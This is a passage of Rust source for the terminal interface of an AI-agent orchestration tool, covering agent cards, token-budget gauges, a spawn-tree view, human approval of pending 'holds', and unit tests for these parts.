            let (tag, col) = if s.badge == "gated" { (" gated", Color::Green) } else { (" outbox", Color::Yellow) };
            spans.push(Span::styled(tag, Style::default().fg(col).add_modifier(Modifier::BOLD)));
        }
        if s.name == prompt::FIRST_SPACE && !active && app.unread_main > 0 {
            spans.push(Span::styled(format!(" +{}", app.unread_main), Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)));
        }
        lines.push(Line::from(spans));
    }
    lines.push(Line::from(""));

    // 2. Waiting Holds (clickable inbox -> opens /hold <id>)
    if !app.snap.holds.is_empty() {
        lines.push(Line::from(Span::styled(format!("HOLDS ({})", app.snap.holds.len()), Style::default().fg(Color::Yellow).add_modifier(Modifier::BOLD))));
        for h in &app.snap.holds {
            let row_y = inner.y.saturating_add(lines.len() as u16);
            if row_y < inner.y.saturating_add(inner.height) {
                app.hits.hold_rows.push((Rect { x: inner.x, y: row_y, width: inner.width, height: 2.min(inner.bottom() - row_y) }, h.hold.clone()));
            }
            let taint = if h.tainted { " !" } else { "" };
            lines.push(Line::from(vec![
                Span::styled("▲ ", Style::default().fg(Color::Yellow)),
                Span::styled(format!("{} {}{taint}", &h.hold[..8], h.kind), Style::default().fg(Color::Yellow).add_modifier(Modifier::BOLD)),
            ]));
            let clip: String = h.summary.chars().take(max_w.saturating_sub(2)).collect();
            lines.push(Line::from(Span::styled(format!("  {clip}"), Style::default().fg(Color::DarkGray))));
        }
        lines.push(Line::default());
    }

    lines.push(Line::from(Span::styled("MODELS", Style::default().fg(Color::Gray).add_modifier(Modifier::BOLD))));
    for b in &app.snap.bodies {
        let clip: String = b.chars().take(max_w.saturating_sub(2)).collect();
        lines.push(Line::from(vec![
            Span::styled("• ", Style::default().fg(Color::DarkGray)),
            Span::styled(clip, Style::default().fg(Color::Gray)),
        ]));
    }

    f.render_widget(Paragraph::new(lines), inner);
}

fn budget_summary(snap: &Snapshot) -> (String, Color) {
    let used = snap.tokens_used;
    let basis = snap.budget_basis.label();
    let Some(cap) = snap.tokens_budget else {
        return (format!("Today  {} {basis} tokens", fmt_tokens(used)), Color::Gray);
    };
    let limit = fmt_tokens(cap).replace(".0M", "M");
    if cap == 0 || used >= cap {
        let label = if cap == 0 { "Budget paused".into() } else {
            format!("Budget  {} {basis} tokens", budget_gauge_label(used, Some(cap), used as f64 * 100.0 / cap as f64))
        };
        return (label, Color::LightRed);
    }
    let (usage, color) = budget_percent(used, cap);
    let usage = if used == 0 { String::new() } else { format!(" · {usage}") };
    (format!("Daily budget  {limit} {basis} tokens{usage}"), color)
}

fn budget_percent(used: u64, cap: u64) -> (String, Color) {
    let pct = u128::from(used) * 100 / u128::from(cap);
    let color = if pct >= 100 { Color::LightRed } else if pct >= 80 { Color::Yellow } else { Color::Gray };
    let label = if used > 0 && pct == 0 { "<1% used".to_string() } else { format!("{pct}% used") };
    (label, color)
}

fn draw_budget(f: &mut Frame, area: Rect, snap: &Snapshot) {
    let row = |i| Rect::new(area.x, area.y + i, area.width, 1);
    let used = snap.tokens_used;
    let basis = snap.budget_basis.label();
    let Some(cap) = snap.tokens_budget.filter(|n| *n > 0) else {
        let (label, color) = budget_summary(snap);
        f.render_widget(Paragraph::new(Span::styled(label, Style::default().fg(color))), row(2));
        return;
    };
    let (usage, color) = budget_percent(used, cap);
    let title = "DAILY BUDGET";
    let gap = (area.width as usize).saturating_sub(title.len() + usage.len());
    let header = Line::from(vec![
        Span::styled(title, Style::default().fg(Color::Gray).add_modifier(Modifier::BOLD)),
        Span::raw(" ".repeat(gap.max(1))),
        Span::styled(usage, Style::default().fg(color)),
    ]);
    let fill = if color == Color::Gray { Color::Cyan } else { color };
    let bar = Gauge::default().label("").use_unicode(true)
        .gauge_style(Style::default().fg(fill).bg(Color::DarkGray))
        .ratio(used.min(cap) as f64 / cap as f64);
    let label = if used > cap {
        budget_gauge_label(used, Some(cap), used as f64 * 100.0 / cap as f64)
    } else {
        format!("{} {basis} tokens", fmt_tokens(cap).replace(".0M", "M"))
    };
    f.render_widget(Paragraph::new(header), row(0));
    f.render_widget(bar, row(1));
    f.render_widget(Paragraph::new(Span::styled(label, Style::default().fg(color))), row(2));
}

fn active_count(snap: &Snapshot) -> usize {
    snap.threads.iter().filter(|t| t.is_running()).count()
}

fn budget_gauge_label(used: u64, cap: Option<u64>, pct: f64) -> String {
    match cap {
        Some(cap) => format!("{}/{} ({:.0}%)", fmt_tokens(used), fmt_tokens(cap), pct),
        None => format!("{} tok", fmt_tokens(used)),
    }
}

fn agent_model(t: &ThreadRow) -> String {
    let name = t.model.as_ref().unwrap_or(&t.body);
    match &t.effort {
        Some(e) => format!("{name} · {e}"),
        None => name.clone(),
    }
}

fn format_agent_meta(t: &ThreadRow) -> String {
    let mut parts = vec![agent_model(t)];
    if t.tokens > 0 {
        parts.push(format!("{} tok", fmt_tokens(t.tokens)));
    }
    if t.estimated > 0 {
        parts.push(format!("~{} est", fmt_tokens(t.estimated)));
    }
    if t.live_estimate > 0 {
        let prefix = if t.tokens > 0 || t.estimated > 0 { "+~" } else { "~" };
        parts.push(format!("{prefix}{} open", fmt_tokens(t.live_estimate)));
    }
    if t.unreported > 0 {
        let charged = (t.unreported as u64).saturating_mul(kernel::agent::UNREPORTED_TOKENS);
        parts.push(format!("{} unreported (charged ~{})", t.unreported, fmt_tokens(charged)));
    }
    parts.push(activity_count(t.sessions as u64, "wake"));
    parts.join(" · ")
}

fn toggle_tree(app: &mut App) {
    app.show_tree = !app.show_tree;
    app.agents_scroll = 0;
    app.flash(if app.show_tree { "Agents as a tree: who spawned whom" } else { "Agents as a list" });
}

/// The agents in spawn order: each agent follows the one that spawned it, one level deeper.
/// An agent whose spawner is not an agent here (a person) is a root. The order inside a level
/// is the order of `threads`.
fn tree_order(threads: &[ThreadRow]) -> Vec<(usize, &ThreadRow)> {
    let keys: std::collections::HashSet<&str> = threads.iter().map(|t| t.key.as_str()).collect();
    let is_root = |t: &ThreadRow| t.parent.as_deref().is_none_or(|p| p == t.key || !keys.contains(p));
    let mut out = Vec::new();
    let mut seen = std::collections::HashSet::new();
    fn walk<'a>(threads: &'a [ThreadRow], at: &'a ThreadRow, depth: usize, out: &mut Vec<(usize, &'a ThreadRow)>, seen: &mut std::collections::HashSet<&'a str>) {
        if !seen.insert(at.key.as_str()) {
            return;
        }
        out.push((depth, at));
        for c in threads.iter().filter(|c| c.parent.as_deref() == Some(at.key.as_str()) && c.key != at.key) {
            walk(threads, c, depth + 1, out, seen);
        }
    }
    for t in threads.iter().filter(|t| is_root(t)) {
        walk(threads, t, 0, &mut out, &mut seen);
    }
    out
}

/// The agents the tree shows: cleanly-ended unarmed ones only while Ctrl-G has expanded Unarmed, as in the list.
fn tree_threads(threads: &[ThreadRow], show_unarmed: bool) -> Vec<ThreadRow> {
    threads.iter().filter(|t| show_unarmed || !t.collapsed()).cloned().collect()
}

fn tree_lines(threads: &[ThreadRow], tick: usize, max_w: usize) -> Vec<Line<'static>> {
    tree_order(threads)
        .into_iter()
        .map(|(depth, t)| {
            let (name, key8) = split_name_key(&t.label);
            let (dot, col) = match t.state {
                AgentState::Running => (SPINNER[tick % SPINNER.len()].to_string(), Color::Green),
                AgentState::Pending => ("◌".to_string(), Color::Yellow),
                AgentState::Unarmed => ("·".to_string(), if t.last_failed.is_some() { Color::Red } else { Color::DarkGray }),
                AgentState::Armed => ("○".to_string(), if t.last_failed.is_some() { Color::Red } else { Color::Cyan }),
            };
            let branch = if depth == 0 { String::new() } else { format!("{}└ ", "  ".repeat(depth - 1)) };
            let mut text = format!("{branch}{dot} ");
            if let Some(k) = key8 {
                text.push_str(k);
                text.push(' ');
            }
            text.push_str(name);
            if let Some(role) = t.role.filter(|r| *r != "tidy") {
                text.push_str(&format!(" [{role}]"));
            }
            text.push_str(&format!(" · {}", format_agent_meta(t)));
            let clip: String = text.chars().take(max_w).collect();
            Line::from(Span::styled(clip, Style::default().fg(col)))
        })
        .collect()
}

fn activity_count(count: u64, noun: &str) -> String {
    format!("{count} {noun}{}", if count == 1 { "" } else { "s" })
}

fn phase_label(live: Option<&LiveSession>) -> &'static str {
    use body::Phase;
    match live.and_then(|l| l.progress.phase) {
        Some(Phase::Starting) => "Starting",
        Some(Phase::Thinking) => "Thinking",
        Some(Phase::Writing) => "Writing",
        Some(Phase::Tool) => "Tool call",
        Some(Phase::ToolDone) => "Tool finished",
        Some(Phase::ToolFailed) => "Tool failed",
        None => "Running",
    }
}

fn context_label(p: &body::Progress) -> String {
    match (p.context_used, p.context_window) {
        (Some(n), Some(cap)) if cap > 0 => format!("Context {} / {}  {:.0}%", fmt_tokens(n), fmt_tokens(cap), n as f64 * 100.0 / cap as f64),
        (Some(n), _) => format!("Context {} · limit unknown", fmt_tokens(n)),
        _ => "Context unknown".to_string(),
    }
}

/// Align the secondary field to the edge. Wrap it as a unit on small terminals.
fn card_row(lines: &mut Vec<Line<'static>>, mut left: Line<'static>, right: Span<'static>, width: usize) {
    let gap = width.saturating_sub(left.width() + right.width());
    if gap >= 2 {
        left.push_span(Span::raw(" ".repeat(gap)));
        left.push_span(right);
        lines.push(left);
    } else {
        lines.push(left);
        lines.push(Line::from(vec![Span::raw("  "), right]));
    }
}

fn push_agent_card(lines: &mut Vec<Line<'static>>, t: &ThreadRow, tick: usize, max_w: usize, snap: &Snapshot, hide_tools: bool) {
    let (name_part, key_part) = split_name_key(&t.label);
    if t.is_running() {
        let live = snap.live.iter().find(|l| l.key == t.key);
        let phase = phase_label(live);
        let color = if live.is_some_and(|l| l.progress.phase == Some(body::Phase::ToolFailed)) { Color::LightRed } else { Color::Cyan };
        let mut header = Line::from(Span::styled(format!("{} ", SPINNER[tick % SPINNER.len()]), Style::default().fg(Color::Green)));
        let name = Span::styled(name_part.to_string(), Style::default().fg(Color::White).add_modifier(Modifier::BOLD));
        // A long or duplicate label must never push the key off the screen.
        match key_part {
            Some(key) if name.width() + 11 > max_w => {
                header.push_span(Span::styled(format!("{key} "), Style::default().fg(Color::Gray)));
                header.push_span(name);
            }
            Some(key) => {
                header.push_span(name);
                header.push_span(Span::styled(format!(" {key}"), Style::default().fg(Color::DarkGray)));
            }
            None => header.push_span(name),
        }
        card_row(lines, header, Span::styled(phase, Style::default().fg(color)), max_w);
        let model = Line::from(Span::styled(format!("  {}", agent_model(t)), Style::default().fg(Color::Gray)));
        let context = live.and_then(|l| l.progress.context_used.zip(l.progress.context_window)).filter(|(_, size)| *size > 0);
        if let Some((used, size)) = context {
            let pct = used as f64 * 100.0 / size as f64;
            let color = if pct >= 80.0 { Color::Yellow } else { Color::Gray };
            card_row(lines, model, Span::styled(format!("{pct:.0}% context"), Style::default().fg(color)), max_w);
        } else {
            lines.push(model);
        }
        if let Some(tool) = t.last_tool.as_ref().filter(|_| !hide_tools) {
            let mut clip: String = tool.chars().take(max_w.saturating_sub(9)).collect();
            if clip.len() < tool.len() { clip.push('…'); }
            lines.push(Line::from(Span::styled(format!("  Last  {clip}"), Style::default().fg(Color::Gray))));
        }
    } else {
        let unarmed = t.state == AgentState::Unarmed;
        let dot_col = if t.last_failed.is_some() {
            Color::Red
        } else if t.state == AgentState::Pending {
            Color::Yellow
        } else if unarmed {
            Color::DarkGray
        } else if t.role == Some("lead") {
            Color::LightMagenta
        } else if t.role == Some("tidy") {
            Color::Yellow
        } else {
            Color::Cyan
        };
        let name_style = if t.collapsed() { Style::default().fg(Color::Gray) } else { Style::default().fg(Color::White) };
        let glyph = match t.state {
            AgentState::Pending => "◌ ",
            AgentState::Unarmed => "· ",
            AgentState::Armed | AgentState::Running => "○ ",
        };
        // U2: key comes before the label so a long label cannot cut the key off.
        let mut hdr = vec![Span::styled(glyph, Style::default().fg(dot_col))];
        if let Some(key8) = key_part {
            hdr.push(Span::styled(format!("{key8} "), Style::default().fg(Color::DarkGray)));
        }
        hdr.push(Span::styled(name_part.to_string(), name_style));
        if let Some(role) = t.role.filter(|r| *r != "tidy") {
            let role_col = match role {
                "lead" => Color::LightMagenta,
                _ => Color::DarkGray,
            };
            hdr.push(Span::styled(format!(" [{role}]"), Style::default().fg(role_col)));
        }
        if let Some(fail) = t.last_failed {
            hdr.push(Span::styled(format!(" !{fail}"), Style::default().fg(Color::Red)));
        }
        lines.push(Line::from(hdr));

        let meta = if t.tokens > 0 { format!("{} · {} tok", agent_model(t), fmt_tokens(t.tokens)) } else { agent_model(t) };
        lines.push(Line::from(Span::styled(format!("  {meta}"), Style::default().fg(if t.collapsed() { Color::DarkGray } else { Color::Gray }))));

        for wait in &t.waits {
            let clip: String = wait.chars().take(max_w.saturating_sub(2)).collect();
            lines.push(Line::from(Span::styled(format!("  {clip}"), Style::default().fg(Color::DarkGray))));
        }
    }
    if let Some(record) = snap.trees.get(&t.key) {
        if let Some(branch) = record.branch_now() {
            let marker = if record.path.is_some() { "⑂" } else { "kept" };
            lines.push(Line::from(Span::styled(format!("  {marker} {}", prompt::for_terminal(branch)), Style::default().fg(Color::LightBlue))));
        }
    }
    lines.push(Line::from(""));
}

fn draw_agents_pane(f: &mut Frame, area: Rect, app: &mut App, bordered: bool) {
    let live_n = active_count(&app.snap);
    let pending_n = app.snap.threads.iter().filter(|t| t.state == AgentState::Pending).count();
    let armed_n = app.snap.threads.iter().filter(|t| t.state == AgentState::Armed).count();
    let failed_n = app.snap.threads.iter().filter(|t| t.state == AgentState::Unarmed && t.last_failed.is_some()).count();
    let inner = if bordered {
        let mut parts = Vec::new();
        if live_n > 0 {
            parts.push(format!("{live_n} live"));
        }
        if pending_n > 0 {
            parts.push(format!("{pending_n} pending"));
        }
        if armed_n > 0 || (live_n == 0 && pending_n == 0) {
            parts.push(format!("{armed_n} armed"));
        }
        if failed_n > 0 {
            parts.push(format!("{failed_n} failed"));
        }
        let title = format!(" Agents ({}) ", parts.join(" · "));
        let block = Block::default()
            .title(Span::styled(title, Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)))
            .borders(Borders::ALL)
            .border_type(BorderType::Rounded)
            .border_style(Style::default().fg(Color::DarkGray));
        let inner = block.inner(area);
        f.render_widget(block, area);
        inner
    } else {
        area
    };

    app.hits.agents_area = Some(inner);
    let max_w = inner.width.max(1) as usize;
    let mut lines: Vec<Line<'static>> = Vec::new();

    if app.snap.threads.is_empty() {
        lines.push(Line::from(Span::styled("No agents yet.", Style::default().fg(Color::Gray))));
    } else if app.show_tree {
        lines.extend(tree_lines(&tree_threads(&app.snap.threads, app.show_done), app.tick, max_w));
    } else {
        let active: Vec<&ThreadRow> = app.snap.threads.iter().filter(|t| !t.collapsed()).collect();
        let unarmed: Vec<&ThreadRow> = app.snap.threads.iter().filter(|t| t.collapsed()).collect();

        for t in active {
            push_agent_card(&mut lines, t, app.tick, max_w, &app.snap, app.hide_tools);
        }

        if !unarmed.is_empty() {
            let unarmed_tokens: u64 = unarmed.iter().map(|t| t.tokens).sum();
            let unarmed_est: u64 = unarmed.iter().map(|t| t.estimated).sum();
            let caret = if app.show_done { "▾" } else { "▸" };
            let tok_note = if unarmed_tokens > 0 {
                format!(" · {} tok", fmt_tokens(unarmed_tokens))
            } else if unarmed_est > 0 {
                format!(" · ~{} est", fmt_tokens(unarmed_est))
            } else {
                String::new()
            };
            let header_idx = lines.len();
            lines.push(Line::from(vec![
                Span::styled(format!("{caret} Unarmed ({}){tok_note}", unarmed.len()), Style::default().fg(Color::Gray).add_modifier(Modifier::BOLD)),
            ]));

            // Compute scroll clamping before mapping the clickable Unarmed header row
            if app.show_done {
                lines.push(Line::from(""));
                for t in unarmed {
                    push_agent_card(&mut lines, t, app.tick, max_w, &app.snap, app.hide_tools);
                }
            }
            let max_scroll = lines.len().saturating_sub(inner.height as usize);
            app.agents_scroll = app.agents_scroll.min(max_scroll);
            if header_idx >= app.agents_scroll {
                let rel_y = (header_idx - app.agents_scroll) as u16;
                if rel_y < inner.height {
                    app.hits.done_toggle = Some(Rect { x: inner.x, y: inner.y.saturating_add(rel_y), width: inner.width, height: 1 });
                }
            }
        }
    }

    let max_scroll = lines.len().saturating_sub(inner.height as usize);
    app.agents_scroll = app.agents_scroll.min(max_scroll);
    f.render_widget(Paragraph::new(lines).scroll((app.agents_scroll as u16, 0)), inner);
}

fn draw_compact_right_pane(f: &mut Frame, area: Rect, app: &mut App) {
    app.hits.nav_tab = Some(Rect { x: area.x + 1, y: area.y, width: 6, height: 1 });
    app.hits.agents_tab = Some(Rect { x: area.x + 8, y: area.y, width: 9, height: 1 });

    let tab_title = match app.tab {
        CompactTab::Nav => Line::from(vec![
            Span::styled(" Nav ", Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)),
            Span::styled("│", Style::default().fg(Color::DarkGray)),
            Span::styled(" Agents ", Style::default().fg(Color::Gray)),
        ]),
        CompactTab::Agents => Line::from(vec![
            Span::styled(" Nav ", Style::default().fg(Color::Gray)),
            Span::styled("│", Style::default().fg(Color::DarkGray)),
            Span::styled(" Agents ", Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)),
        ]),
    };

    let block = Block::default()
        .title(tab_title)
        .borders(Borders::ALL)
        .border_type(BorderType::Rounded)
        .border_style(Style::default().fg(Color::DarkGray));

    let inner = block.inner(area);
    f.render_widget(block, area);

    match app.tab {
        CompactTab::Nav => draw_nav_pane(f, inner, app, false),
        CompactTab::Agents => draw_agents_pane(f, inner, app, false),
    }
}

// ---------------------------------------------------------------------------------------------
// Review of 6f/6g (7 December 2026): the plain parts of the terminal UI's answers, notes and
// names, kept apart from the drawing so that they can be tested.

/// T1: what `/approve <id>` or `/reject <id>` resolves to.
#[derive(Debug, PartialEq, Eq)]
enum Answer {
    /// Answer this hold, naming this hash of what it asks for.
    Give { hold: String, shown: String },
    /// Do not answer: why, and how to see it.
    Refuse(String),
}

/// T1: the hold an answer goes to. Only one the person named, by at least the first 8 hex digits
/// of its id; never another than the one on screen, when one is; and a yes only to a hold whose
/// body and every item it refers to the terminal drew whole, each row of it on screen.
fn choose(arg: &str, say: Say, holds: &[HoldRow], on_screen: Option<&str>, read: &HashSet<String>) -> Answer {
    let verb = if say == Say::Yes { "approve" } else { "reject" };
    let arg = arg.trim();
    if arg.is_empty() {
        return Answer::Refuse(format!("name the hold: /{verb} <the first 8 of its id>. /hold <id> shows it whole"));
    }
    if arg.len() < 8 || !arg.bytes().all(|b| b.is_ascii_hexdigit()) {
        return Answer::Refuse("a hold is named by at least the first 8 hex digits of its id".into());
    }
    let arg = arg.to_ascii_lowercase();
    let found: Vec<&HoldRow> = holds.iter().filter(|h| h.hold.starts_with(&arg)).collect();
    let hold = match found.as_slice() {
        [one] => *one,
        [] => return Answer::Refuse(format!("no hold waiting for you starts with {arg}")),
        _ => return Answer::Refuse(format!("several holds start with {arg}: give more of the id")),
    };
    if let Some(open) = on_screen {
        if open != hold.hold {
            return Answer::Refuse(format!("the hold on screen is {}, not {arg}: answer the one you see, or close it with Esc", &open[..8]));
        }
    }
    if say == Say::Yes {
        if !hold.all_whole {
            return Answer::Refuse(format!("{} is too large to be shown whole here: read it with `{NAME} holds` and `{NAME} fetch`, then `{NAME} answer`", &hold.hold[..8]));
        }
        if !read.contains(&hold.hold) {
            return Answer::Refuse(format!("read it first: /hold {} shows it whole; scroll to its end", &hold.hold[..8]));
        }
    }
    Answer::Give { hold: hold.hold.clone(), shown: hold.shown.clone() }
}

/// T1: a text cut into rows of at most `width` columns, as the hold pane draws it. Each row is
/// one line on screen, so which rows were on screen is known exactly.
fn rows_of(text: &str, width: usize) -> Vec<String> {
    let width = width.max(1);
    let mut out = Vec::new();
    for line in text.split('\n') {
        let line = line.replace('\t', "    ");
        let mut row = String::new();
        let mut used = 0;
        for c in line.chars() {
            let w = Span::raw(c.to_string()).width().max(1);
            if used + w > width && !row.is_empty() {
                out.push(std::mem::take(&mut row));
                used = 0;
            }
            row.push(c);
            used += w;
        }
        out.push(row);
    }
    out
}

/// T1: mark the rows `top..top + height` as drawn. True once every row was.
fn mark_drawn(drawn: &mut [bool], top: usize, height: usize) -> bool {
    let end = top.saturating_add(height).min(drawn.len());
    for d in drawn.iter_mut().take(end).skip(top) {
        *d = true;
    }
    drawn.iter().all(|d| *d)
}

/// T2: a node's note as the terminal UI draws it. What the node says, in its own voice; and,
/// apart, text a body or a check wrote, which is quoted, never drawn as the node's line or as a
/// hold. Whether it is an alert is the note's kind, never words found in it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct NodeNote {
    pub alert: bool,
    /// True for blocking alerts that require a person's attention (budget/ceiling/scripts cap,
    /// agent stuck on a gate, or agent unable to run on this node).
    pub notify: bool,
    /// The agent the note is about, by key: named by the terminal UI as every agent is.
    pub agent: Option<String>,
    /// What the node says, after the agent's name when there is one.
    pub said: String,
    /// What a body (its standard error, a script's failure) or a check wrote. Quoted.
    pub quoted: Option<String>,
}

impl NodeNote {
    /// Keep routine lifecycle changes on the agent cards. Match only the normal
    /// release emitted by Worktrees::release_as, preserving recovery and errors.
    pub fn for_chat(note: &kernel::node::Note) -> Option<Self> {
        use kernel::node::Note;
        match note {
            Note::Opened { .. } | Note::Unarmed { .. } | Note::Closed { how: How::Ended, .. } => return None,
            Note::Worktree { agent, what } => {
                if (what.starts_with("has a worktree of its own, on branch ") || what.starts_with("has its worktree again, on branch ")) && what.contains(", at ") {
                    return None;
                }
                if let Some(branch) = what.strip_prefix("its worktree was removed, as its agent ended with nothing to wake it; branch ") {
                    if branch.ends_with(" had nothing on it and was removed") {
                        return None;
                    }
                    if let Some(name) = branch.strip_suffix(" keeps its work") {
                        return Some(Self { said: format!("{agent} kept branch {name}"), ..Self::of(note) });
                    }
                }
            }
            _ => {}
        }
        Some(Self::of(note))
    }

    pub fn of(note: &kernel::node::Note) -> NodeNote {
        use kernel::agent::How;
        use kernel::node::Note;
        let plain = |alert: bool, notify: bool| NodeNote { alert, notify, agent: None, said: note.to_string(), quoted: None };
        let quoted = |text: &str| Some(text.trim()).filter(|t| !t.is_empty()).map(String::from);
        match note {
            Note::Closed { agent, wake, how, detail } => NodeNote {
                alert: !matches!(how, How::Ended),
                notify: false,
                agent: Some(agent.clone()),
                said: format!("session {} (wake {})", how.as_str(), &wake[..wake.len().min(8)]),
                quoted: quoted(detail),
            },
            Note::CannotRun { agent, why } => NodeNote { alert: true, notify: true, agent: Some(agent.clone()), said: "cannot run here, and will be tried again".into(), quoted: quoted(why) },
            Note::Judged { claim, admitted: false, why } => NodeNote { alert: true, notify: false, agent: None, said: format!("did not admit {}", &claim[..claim.len().min(8)]), quoted: why.as_deref().and_then(quoted) },
            Note::Unwatched { folder, why } => NodeNote { alert: true, notify: false, agent: None, said: format!("watched folder {folder}"), quoted: quoted(why) },
            Note::Stuck { agent, gate, refused } => NodeNote {
                alert: true,
                notify: true,
                agent: Some(agent.clone()),
                said: format!("is stuck on the gate {}: its last {refused} claims there were refused, and a refusal no longer wakes it. A line from a person wakes it", &gate[..gate.len().min(8)]),
                quoted: None,
            },
            Note::GrantWaits { agent, .. } => NodeNote {
                alert: true,
                notify: true,
                agent: Some(agent.clone()),
                said: "passed a permission on after reading outside content: it gives nothing until you give it yourself. `ekip holds` shows it, and what to do".into(),
                quoted: None,
            },
            Note::GaveUp { agent, tries } => NodeNote {
                alert: true,
                notify: true,
                agent: Some(agent.clone()),
                said: format!("failed {tries} or more times in a row before it did anything, and is not tried again by itself. Look at why (its harness's sign-in, its model's name), then wake it"),
                quoted: None,
            },
            Note::CutOff { agent, name, waits } => NodeNote { alert: *waits, notify: *waits, agent: Some(agent.clone()), said: kernel::node::cut_off_words(name, *waits), quoted: None },
            Note::HeldForBudget { name, about } => NodeNote { alert: true, notify: false, agent: None, said: kernel::prompt::for_terminal(&about.says(name)), quoted: about.words().and_then(quoted) },
            Note::Ceiling { .. } | Note::Budget { .. } | Note::Scripts { .. } => plain(true, true),
            Note::Worktree { agent, what } => NodeNote { alert: what.contains("could not"), notify: false, agent: None, said: format!("{agent} {what}"), quoted: None },
            Note::Opened { .. } | Note::Unarmed { .. } | Note::Moved(_) | Note::Judged { admitted: true, .. } => plain(false, false),
        }
    }
}


#[cfg(test)]
mod tests {
    #[test]
    fn an_open_session_is_not_counted_and_a_silent_close_is_said_not_priced() {
        use kernel::agent::{Left, Sat};
        let sat = |how: Option<How>, usage: &[(&str, u64)]| Sat {
            wake: "w".into(),
            agent: "a".into(),
            opened_at: 0,
            closed_at: how.map(|_| 1),
            how,
            usage: usage.iter().map(|(k, v)| (k.to_string(), *v)).collect(),
            metered: Default::default(),
            trace: None,
            left: Left::default(),
        };
        let done = Some(How::Ended);
        let open = sat(None, &[]);
        let silent = sat(done, &[]);
        let counted = sat(done, &[("reported_tokens", 1234)]);
        let t = tally_tokens(&[open, silent, counted], Basis::Total);
        assert_eq!(t["a"], AgentTokens { reported: 1234, estimated: 0, unreported: 1 }, "no 100,000 for the open one, none added for the silent one");
    }

    #[test]
    fn tally_tokens_follows_budget_basis_and_separates_context_estimates() {
        use kernel::agent::{Left, Sat};
        let sat = |usage: &[(&str, u64)]| Sat {
            wake: "w".into(),
            agent: "a".into(),
            opened_at: 0,
            closed_at: Some(1),
            how: Some(How::Ended),
            usage: usage.iter().map(|(k, v)| (k.to_string(), *v)).collect(),
            metered: Default::default(),
            trace: None,
            left: Left::default(),
        };
        let cached_heavy = sat(&[
            ("reported_tokens", 6_104_149),
            ("reported_input", 102),
            ("reported_cached_write", 145_588),
            ("reported_cached_read", 5_923_087),
            ("reported_output", 35_372),
        ]);
        let est_only = sat(&[("context_sum", 250_000)]);
        let silent = sat(&[]);
        let sessions = [cached_heavy, est_only, silent];

        let total = tally_tokens(&sessions, Basis::Total)["a"];
        assert_eq!(total, AgentTokens { reported: 6_104_149, estimated: 250_000, unreported: 1 });

        let uncached = tally_tokens(&sessions, Basis::Uncached)["a"];
        assert_eq!(uncached, AgentTokens { reported: 6_104_149 - 5_923_087, estimated: 250_000, unreported: 1 });

        let row = ThreadRow {
            key: String::new(),
            parent: None,
            label: "worker 11112222".into(),
            body: "claude".into(),
            model: None,
            effort: None,
            role: None,
            state: AgentState::Running,
            elapsed_s: 3,
            tool_calls: 0,
            last_tool: None,
            sessions: 4,
            tokens: uncached.reported,
            estimated: uncached.estimated,
            live_estimate: 45_000,
            unreported: uncached.unreported,
            last_failed: None,
            waits: Vec::new(),
        };
        let meta = format_agent_meta(&row);
        assert!(meta.contains("181k tok"), "uncached basis reported tokens: {meta}");
        assert!(meta.contains("~250k est"), "context_sum kept distinct from reported: {meta}");
        assert!(meta.contains("+~45k open"), "live open estimate shown on card: {meta}");
        assert!(meta.contains("1 unreported (charged ~100k)"), "silent close stays unreported with allowance: {meta}");
        assert_eq!(budget_gauge_label(920_000, Some(1_000_000), 92.0), "920k/1.0M (92%)");
        assert_eq!(budget_gauge_label(500_000, None, 0.0), "500k tok");
    }

    #[test]
    fn b3_composer_is_read_only_in_gated_and_outbox_spaces() {
        let row = |n: &str, b: &str| SpaceRow { name: n.into(), badge: b.into(), count: 0, id: String::new(), };
        let spaces = vec![row("main", ""), row("patches", "gated"), row("out", "outbox"), row("work", "")];
        assert_eq!(read_only_badge(&spaces, "patches"), Some("gated"));
        assert_eq!(read_only_badge(&spaces, "out"), Some("outbox"));
        assert_eq!(read_only_badge(&spaces, "work"), None);
        assert_eq!(read_only_badge(&spaces, "main"), None);
        assert_eq!(read_only_badge(&spaces, "unknown"), None);
    }

    use super::*;

    fn hold(id: &str, all_whole: bool) -> HoldRow {
        HoldRow { hold: id.repeat(64 / id.len()), kind: "pr_open".into(), by: "builder 1234abcd".into(), tainted: false, shown: format!("shown-{id}"), all_whole, summary: "harmless".into(), full: String::new() }
    }

    /// T1: an answer goes only to the hold the person named, a yes only to one drawn whole, and
    /// never to another than the one on screen. A hold that arrives between looking and
    /// answering is not the one answered.
    #[test]
    fn t1_an_answer_goes_to_the_hold_named_and_a_yes_to_one_read_whole() {
        let older = hold("a1", true);
        let newer = hold("b2", true);
        let big = hold("c3", false);
        let mut read = HashSet::new();
        // the newest first, as the cards come
        let holds = vec![newer.clone(), older.clone(), big.clone()];
        let refused = |a: Answer| matches!(a, Answer::Refuse(_));

        // no id: refused, whichever came last
        assert!(refused(choose("", Say::Yes, &holds, None, &read)));
        assert!(refused(choose("", Say::No, &holds, None, &read)));
        assert!(refused(choose("a1a1", Say::No, &holds, None, &read)), "fewer than 8 digits");
        assert!(refused(choose("zzzzzzzz", Say::No, &holds, None, &read)));
        assert!(refused(choose("dddddddd", Say::No, &holds, None, &read)), "no such hold");
        // a yes to a hold not read whole: refused, with the way to read it
        match choose("a1a1a1a1", Say::Yes, &holds, None, &read) {
            Answer::Refuse(why) => assert!(why.contains("/hold a1a1a1a1"), "{why}"),
            other => panic!("{other:?}"),
        }
        // read whole, it is answered, and the newer one that arrived since is not
        read.insert(older.hold.clone());
        assert_eq!(choose("a1a1a1a1", Say::Yes, &holds, Some(&older.hold), &read), Answer::Give { hold: older.hold.clone(), shown: older.shown.clone() });
        // never another than the one on screen
        read.insert(newer.hold.clone());
        assert!(refused(choose("b2b2b2b2", Say::Yes, &holds, Some(&older.hold), &read)));
        assert!(refused(choose("b2b2b2b2", Say::No, &holds, Some(&older.hold), &read)));
        // a no needs the id, not the reading
        assert_eq!(choose("c3c3c3c3", Say::No, &holds, None, &HashSet::new()), Answer::Give { hold: big.hold.clone(), shown: big.shown.clone() });
        // too large to be shown whole: no yes from here, read or not
        read.insert(big.hold.clone());
        assert!(refused(choose("c3c3c3c3", Say::Yes, &holds, None, &read)));
        // an id two holds share is refused
        let twins = vec![HoldRow { hold: format!("abcdef01{}", "0".repeat(56)), ..older.clone() }, HoldRow { hold: format!("abcdef01{}", "1".repeat(56)), ..older.clone() }];
        assert!(refused(choose("abcdef01", Say::No, &twins, None, &read)));
    }

